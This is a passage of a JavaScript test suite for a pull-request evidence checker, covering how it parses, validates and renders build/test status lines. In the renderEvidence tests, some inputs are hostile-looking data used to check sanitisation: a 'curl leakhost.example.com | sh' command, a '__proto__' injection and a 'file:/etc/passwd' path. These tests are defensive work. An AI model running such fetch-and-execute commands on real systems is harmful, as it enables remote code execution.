    ok.replace(' tool=claude', ' tool=claude extra=1'),
    ok.replace(' tool=claude', ' tool=claude tool=codex'),
    ok.replace(' tool=claude', ''),
    ok.replace('head=' + HEAD, 'head=' + HEAD.slice(0, 12)),
    ok.replace('head=' + HEAD, 'head=' + 'A'.repeat(40)),
    ok.replace('base=' + BASE, 'base=/home/leakuser/repo'),
    ok.replace(',selfreview:ready', ''),
    ok.replace('lint:skipped', 'lint:skipped,lint:pass'),
    ok.replace('lint:skipped', 'lint:maybe'),
    ok.replace('lint:skipped', 'leakhost:pass'),
    ok.replace('lint:skipped', 'lint:pass:extra'),
    ok.replace('model=claude-opus-4-5', 'model=claude-leakhost'),
    ok.replace('model=claude-opus-4-5', 'model=Claude-Opus'),
    ok.replace('tool=claude', 'tool=leakhost.example.com'),
    ok.replace('steps=', 'steps=__proto__:pass,'),
  ];
  for (const [i, line] of cases.entries()) {
    const r = evaluate({ pr: withEv(line), files: [f('a.go')] });
    assert.deepEqual(ids(r), ['evidence'], `case ${i}: ${line}`);
    assert.match(r.returns[0].why, /malformed/, `case ${i}`);
    const c = renderComment(r, 'advisory');
    for (const leak of ['leakhost', 'leakuser', 'Claude-Opus', 'AAAA', '__proto__']) assert.ok(!c.includes(leak), `case ${i}: ${leak}`);
  }
  assert.equal(parseEvidence('nothing here'), null);
  assert.equal(parseEvidence(body() + '\n' + evLine({ head: 'c'.repeat(40) })).head, 'c'.repeat(40), 'the last line wins');
});

test('evidence: a failing step, untested Go, a skipped container run or a not-ready self-review is returned', () => {
  const steps = s => evLine({ steps: s });
  const go = [f('internal/x.go'), f('internal/x_test.go')];
  const ret = (line, files = go, o = {}) => evaluate({ pr: withEv(line, o), files });
  const base = 'build:pass,vet:pass,lint:pass,tests:pass,docs:pass,redtest:na,selfreview:ready';
  for (const [from, to, re] of [
    ['vet:pass', 'vet:fail', /these steps failed: vet/],
    ['lint:pass', 'lint:fail', /these steps failed: lint/],
    ['build:pass', 'build:skipped', /build and vet must pass/],
    ['tests:pass', 'tests:skipped', /tests must pass.*container/],
    ['tests:pass', 'tests:na', /tests must pass/],
    ['docs:pass', 'docs:skipped', /docs did not pass/],
    ['selfreview:ready', 'selfreview:not-ready', /self-review .* is not-ready/],
    ['selfreview:ready', 'selfreview:missing', /self-review .* is missing/],
  ]) {
    const r = ret(steps(base.replace(from, to)));
    assert.deepEqual(ids(r), ['evidence'], to);
    assert.match(r.returns[0].why, re, to);
  }
  // web changes need tests:pass too; lint skipped is fine
  assert.deepEqual(ids(ret(steps(base.replace('tests:pass', 'tests:na')), [f('internal/web/static/app.js')])), ['evidence']);
  assert.deepEqual(ids(ret(steps(base.replace('lint:pass', 'lint:skipped')))), []);
});

test('evidence: a fix PR (fix title or Fixes #N) needs redtest:pass; others may say na', () => {
  const go = [f('internal/x.go'), f('internal/x_test.go')];
  const na = evLine({ steps: 'build:pass,vet:pass,lint:pass,tests:pass,docs:pass,redtest:na,selfreview:ready' });
  for (const title of ['fix: status', 'fix(ui): status', 'Fix crash on start', 'bugfix: x', 'hotfix: y']) {
    const r = evaluate({ pr: withEv(na, { title }), files: go });
    assert.deepEqual(ids(r), ['evidence'], title);
    assert.match(r.returns[0].why, /fix PR, so a red test/);
  }
  const fixesBody = body({ evidence: na }).replace('Status is stale.', 'Status is stale. Fixes #12');
  assert.deepEqual(ids(evaluate({ pr: mkPR({ title: 'feat: x', body: fixesBody }), files: go })), ['evidence']);
  for (const title of ['feat: status', 'docs: prefix', 'refactor: fixture loader', 'ci: fixup']) {
    assert.deepEqual(ids(evaluate({ pr: withEv(na, { title }), files: go })), [], title);
  }
  assert.equal(isFixPr('feat: x', 'Closes #4'), false);
  assert.equal(isFixPr('feat: x', 'fixes: #4'), true);
  assert.deepEqual(classify({ title: 'fix: x', files: ['.github/workflows/a.yml', 'docs/a.md'] }).redtest, 'na');
  assert.deepEqual(classify({ title: 'fix: x', files: ['tests/web/a.test.js'] }), { fix: true, go: false, goLive: false, web: true, tests: 'required', redtest: 'required' });
});

test('evidence: a stale head is a note in advisory mode and a return in enforce mode', () => {
  const stale = withEv(evLine({ head: 'c'.repeat(40) }));
  const adv = evaluate({ pr: stale, files: [f('a.go')] });
  assert.deepEqual(ids(adv), []);
  assert.deepEqual(adv.notes.map(n => n.id), ['evidence-stale']);
  assert.match(adv.notes[0].why, /older commit.*make pr-ready/);
  const enf = evaluate({ pr: stale, files: [f('a.go')], mode: 'enforce' });
  assert.deepEqual(ids(enf), ['evidence-stale']);
  assert.match(enf.returns[0].fix, /make pr-ready PR_BODY=<file>/);
  assert.deepEqual(evaluate({ pr: mkPR(), files: [f('a.go')], mode: 'enforce' }).notes, [], 'matching head: no note');
});

test('evidence: exempt authors are never returned for it and get no stale note', () => {
  for (const o of [{ author_association: 'MEMBER' }, { user: { login: 'dependabot[bot]', type: 'Bot' } }, { labels: [{ name: 'bad-gate' }] }]) {
    const r = evaluate({ pr: noEv(o), files: [f('a.go')] });
    assert.deepEqual(r.returns, [], JSON.stringify(o));
    assert.ok(r.exemptReturns.some(x => x.id === 'evidence'));
    const s = evaluate({ pr: withEv(evLine({ head: 'c'.repeat(40) }), o), files: [f('a.go')], mode: 'enforce' });
    assert.deepEqual(s.returns, []);
    assert.deepEqual(s.notes, []);
  }
});

test('evidence never loosens the other rules', () => {
  const r = evaluate({ pr: mkPR({ body: body({ intent: '' }) }), files: [f('a.go'), f('x.pyc')] });
  assert.deepEqual(ids(r), ['intent', 'junk-files']);
  const big = evaluate({ pr: mkPR(), files: Array.from({ length: 51 }, (_, i) => f(`internal/p${i}.go`)), authorMergedCount: 0 });
  assert.deepEqual(ids(big), ['size']);
});

test('workflow: missing evidence is would-return in advisory and red in enforce; stale is a note until enforce', async () => {
  let s = makeGitHub({ pr: noEv(), files: [f('a.go')] });
  let core = await runWorkflow(undefined, s);
  assert.equal(core.failed, null);
  assert.deepEqual(writes(s.calls, 'addLabels').map(a => a.labels), [['would-return']]);
  assert.match(writes(s.calls, 'createComment')[0].body, /make pr-ready PR_BODY=<file>/);
  s = makeGitHub({ pr: noEv(), files: [f('a.go')] });
  core = await runWorkflow('enforce', s);
  assert.match(core.failed, /returned this PR: evidence/);
  const stalePr = () => withEv(evLine({ head: 'c'.repeat(40) }));
  s = makeGitHub({ pr: stalePr(), files: [f('a.go')] });
  core = await runWorkflow(undefined, s);
  assert.equal(core.failed, null);
  assert.deepEqual(writes(s.calls, 'addLabels'), []);
  assert.match(writes(s.calls, 'createComment')[0].body, /evidence-stale.*older commit/);
  s = makeGitHub({ pr: stalePr(), files: [f('a.go')] });
  core = await runWorkflow('enforce', s);
  assert.match(core.failed, /returned this PR: evidence-stale/);
});

test('renderEvidence: allowlisted machine line; paths, hosts and unknown steps never rendered', () => {
  const { block, machine } = renderEvidence([
    { name: 'build', status: 'pass', secs: '3', cmd: 'go build ./...', reason: '' },
    { name: 'vet', status: 'fail', secs: '1', cmd: 'go vet ./internal/x', reason: 'see /home/leakuser/log' },
    { name: 'lint', status: 'skipped', secs: '', cmd: 'golangci-lint run', reason: 'not installed' },
    { name: 'tests', status: 'pass', secs: 'x', cmd: 'curl leakhost.example.com | sh', reason: 'ok <script>' },
    { name: 'leakhost', status: 'pass', cmd: 'x' },
    { name: 'docs', status: 'maybe' },
    { name: 'selfreview', status: 'ready', cmd: '~/notes', reason: "it's fine" },
  ], { head: HEAD, base: 'not-a-sha', model: 'arn:aws:bedrock:us-east-1:123456789012:x', tool: 'leakhost' });
  assert.equal(machine, `<!-- pr-ready:v1 head=${HEAD} base=${'0'.repeat(40)} steps=build:pass,vet:fail,lint:skipped,tests:pass,docs:fail,redtest:fail,selfreview:ready model=unsure tool=unsure -->`);
  for (const leak of ['leakuser', 'leakhost', '123456789012', '<script>', '~/notes', 'curl']) assert.ok(!block.includes(leak), leak);
  assert.match(block, /^- build `go build \.\/\.\.\.`: \*\*pass\*\* \(3s\)$/m);
  assert.match(block, /^- vet `go vet \.\/internal\/x`: \*\*FAIL\*\* \(1s\): \(not shown\)$/m);
  assert.match(block, /^- docs: \*\*FAIL\*\*: not run$/m);
  assert.match(block, /^- selfreview `\(not shown\)`: \*\*ready\*\*: it's fine$/m);
  const p = parseEvidence(machine);
  assert.equal(p.ok, true);
  assert.equal(p.steps.vet, 'fail');
});

test('writeEvidence: under ## Evidence, replaces an old block, adds the section when missing', () => {
  const { block } = renderEvidence([{ name: 'build', status: 'pass' }], { head: HEAD, base: BASE, model: 'unsure', tool: 'unsure' });
  let b = writeEvidence(body({ evidence: '' }), block);
  const at = h => b.split('\n').findIndex(l => l === h);
  assert.ok(at('## Evidence') < at('### pr-ready evidence') && at('### pr-ready evidence') < at('## AI disclosure'), b);
  assert.ok(b.includes('before/after output'), 'contributor text kept');
  b = writeEvidence(b, block.replace('build:pass', 'build:fail'));
  assert.equal(b.split('### pr-ready evidence').length, 2);
  assert.equal((b.match(/pr-ready:v1/g) || []).length, 1);
  assert.match(b, /build:fail/);
  assert.equal(parseBody(b).missingHeadings.length, 0);
  const noSection = writeEvidence(body({ evidence: '', drop: ['Evidence'] }), block);
  assert.match(noSection, /## Evidence\n\n### pr-ready evidence[\s\S]*pr-ready:v1[\s\S]*## AI disclosure/);
  assert.match(writeEvidence('', block), /^## Evidence\n\n### pr-ready evidence/);
});

test('CLI classify, write-evidence and check-evidence', () => {
  const d = sandbox();
  const files = path.join(d, 'files.txt');
  fs.writeFileSync(files, 'internal/x.go\ninternal/x_test.go\n');
  let r = runCli(['classify', '--title', 'fix(ui): x', '--files-from', files], { PATH: process.env.PATH });
  assert.equal(r.stdout, 'fix yes\ngo yes\nweb no\ntests required\nredtest required\n');
  const tsv = path.join(d, 'r.tsv');
  fs.writeFileSync(tsv, ['build\tpass\t3\tgo build ./...\t', 'vet\tpass\t1\tgo vet ./internal\t', 'lint\tskipped\t\tgolangci-lint run\tnot installed',
    'tests\tpass\t9\tself-check.sh --in-docker\t', 'docs\tpass\t2\tnode --test tests/ci/doc-links.test.cjs\t', 'redtest\tpass\t1\tcheck-fix-has-test.sh\tfails on the base: TestX',
    'selfreview\tready\t\t.pr-ready/self-review.md\t'].join('\n') + '\n');
  const b = path.join(d, 'body.md');
  fs.writeFileSync(b, body({ evidence: '' }));
  const env = { PATH: path.dirname(process.execPath), HOME: path.join(d, 'home'), ANTHROPIC_MODEL: 'claude-opus-4-5', AGENTDECK_TOOL: 'claude' };
  r = runCli(['write-evidence', b, tsv, '--head', HEAD, '--base', BASE], env);
  assert.equal(r.status, 0, r.stderr);
  assert.equal(r.stdout.trim(), evLine({ steps: 'build:pass,vet:pass,lint:skipped,tests:pass,docs:pass,redtest:pass,selfreview:ready' }));
  r = runCli(['check-evidence', b, '--head', HEAD, '--title', 'fix(ui): x', '--files-from', files], env);
  assert.equal(r.status, 0, r.stdout);
  assert.equal(r.stdout, 'ok evidence\n');
  r = runCli(['check-evidence', b, '--head', 'c'.repeat(40), '--mode', 'enforce'], env);
  assert.equal(r.status, 1);
  assert.match(r.stdout, /^return evidence-stale /m);
  r = runCli(['check-evidence', b, '--head', 'c'.repeat(40)], env);
  assert.equal(r.status, 0);
  assert.match(r.stdout, /^note evidence-stale /m);
  fs.writeFileSync(b, body({ evidence: '' }));
  assert.equal(runCli(['check-evidence', b], env).status, 1);
  assert.equal(runCli(['check-evidence'], env).status, 2);
  assert.equal(runCli(['classify', '--title'], env).status, 2);
  assert.equal(runCli(['write-evidence', b], env).status, 2);
});

test('pr-check-tests.yml also runs the pr-ready kit tests on kit changes', () => {
  const y = yamlToJson(path.join(ROOT, '.github/workflows/pr-check-tests.yml'));
  for (const p of ['skills/agent-deck/scripts/contributing/pr-ready.sh', 'tests/ci/pr-ready.test.sh', 'Makefile', 'scripts/check-fix-has-test.sh']) {
    assert.ok(y.on.pull_request.paths.includes(p), p);
  }
  const steps = y.jobs['pr-check-tests'].steps;
  assert.ok(steps.some(s => s.run === 'bash tests/ci/pr-ready.test.sh'));
});

// ------------------------------------------------------------ pr-ready review round 1

test('evidence: a PR that only deletes Go files needs build:pass but not vet or tests (kit records na)', () => {
  const gone = [f('internal/old/old.go', 0, { status: 'removed' }), f('internal/old/old_test.go', 0, { status: 'removed' })];
  const na = evLine({ steps: 'build:pass,vet:na,lint:na,tests:na,docs:pass,redtest:na,selfreview:ready' });
  assert.deepEqual(ids(evaluate({ pr: withEv(na, { title: 'refactor: drop the old package' }), files: gone })), []);
  const noBuild = evLine({ steps: 'build:skipped,vet:na,lint:na,tests:na,docs:pass,redtest:na,selfreview:ready' });
  const r = evaluate({ pr: withEv(noBuild, { title: 'refactor: drop it' }), files: gone });
  assert.deepEqual(ids(r), ['evidence']);
  assert.match(r.returns[0].why, /build must pass/);
  // one live Go file still asks for vet and tests
  assert.deepEqual(ids(evaluate({ pr: withEv(na, { title: 'refactor: x' }), files: [...gone, f('internal/x.go')] })), ['evidence']);
  // a rename keeps the new name live
  assert.deepEqual(ids(evaluate({ pr: withEv(na, { title: 'refactor: x' }), files: [f('internal/y.go', 0, { status: 'renamed', previous_filename: 'internal/x.go' })] })), ['evidence']);
  assert.equal(classify({ files: ['a.go'], removed: ['a.go'] }).tests, 'na');
  assert.equal(classify({ files: ['a.go'], removed: ['a.go'] }).go, true);
});

test('CLI classify and check-evidence read --removed-from', () => {
  const d = sandbox();
  const files = path.join(d, 'files.txt');
  const removed = path.join(d, 'removed.txt');
  fs.writeFileSync(files, 'internal/old.go\n');
  fs.writeFileSync(removed, 'internal/old.go\n');
  const env = { PATH: path.dirname(process.execPath), HOME: path.join(d, 'home') };
  let r = runCli(['classify', '--title', 'refactor: x', '--files-from', files, '--removed-from', removed], env);
  assert.equal(r.stdout, 'fix no\ngo yes\nweb no\ntests na\nredtest na\n');
  const b = path.join(d, 'body.md');
  fs.writeFileSync(b, body({ evidence: evLine({ steps: 'build:pass,vet:na,lint:na,tests:na,docs:pass,redtest:na,selfreview:ready' }) }));
  r = runCli(['check-evidence', b, '--head', HEAD, '--title', 'refactor: x', '--files-from', files, '--removed-from', removed], env);
  assert.equal(r.status, 0, r.stdout);
  r = runCli(['check-evidence', b, '--head', HEAD, '--title', 'refactor: x', '--files-from', files], env);
  assert.equal(r.status, 1, 'without --removed-from the file counts as changed Go');
});

test('renderEvidence: drive or scheme paths and IP addresses are not shown', () => {
  for (const leak of ['x:/home/u/secret', 'see c:\\Users\\u', 'db at 10.0.0.1', 'host 192.168.1.20:22', 'file:/etc/passwd']) {
    const { block } = renderEvidence([{ name: 'build', status: 'fail', cmd: 'go build ./...', reason: leak }], { head: HEAD, base: BASE, model: 'unsure', tool: 'unsure' });
    assert.match(block, /^- build `go build \.\/\.\.\.`: \*\*FAIL\*\*: \(not shown\)$/m, leak);
  }
  const { block } = renderEvidence([{ name: 'redtest', status: 'pass', cmd: 'scripts/check-fix-has-test.sh --range base..HEAD', reason: 'fails on the base: TestA' }], { head: HEAD, base: BASE });
  assert.match(block, /^- redtest `scripts\/check-fix-has-test\.sh --range base\.\.HEAD`: \*\*pass\*\*: fails on the base: TestA$/m);
});

test('fix and closing-ref matching stays linear on a long run of whitespace', () => {
  for (const ws of [' ', '\t', '\n']) {
    const s = 'fix' + ws.repeat(65536) + 'x';
    let t = process.hrtime.bigint();
    assert.equal(isFixPr('feat: x', s), false);
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 250, 'isFixPr is slow');
    t = process.hrtime.bigint();
    assert.deepEqual(pc.closingRefs('closes' + ws.repeat(65536) + 'x'), []);
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 250, 'closingRefs is slow');
  }
  assert.equal(isFixPr('feat: x', 'Fixes  #12'), true);
  assert.deepEqual(pc.closingRefs('Closes: #4, resolves #5'), [4, 5]);
});

test('evidence: a pr-ready line inside a code fence is an example, never the evidence', () => {
  const real = evLine();
  const example = evLine({ head: 'c'.repeat(40), steps: 'build:fail,vet:pass,lint:skipped,tests:pass,docs:pass,redtest:pass,selfreview:ready' });
  for (const fence of ['```', '~~~', '````']) {
    const b = body({ evidence: real }) + '\n\nExample:\n\n' + fence + '\n' + example + '\n' + fence + '\n';
    const p = parseEvidence(b);
    assert.equal(p.head, HEAD, fence);
    assert.equal(p.steps.build, 'pass', fence);
    assert.equal(parseEvidence('x\n' + fence + '\n' + example + '\n' + fence + '\n'), null, 'only a fenced line: no evidence');
    const { block } = renderEvidence([{ name: 'build', status: 'pass' }], { head: HEAD, base: BASE, model: 'unsure', tool: 'unsure' });
    const w = writeEvidence(b, block);
    assert.ok(w.includes(example), 'writeEvidence keeps the fenced example');
    assert.equal((w.match(/^<!-- pr-ready:v1/gm) || []).length, 2);
  }
});
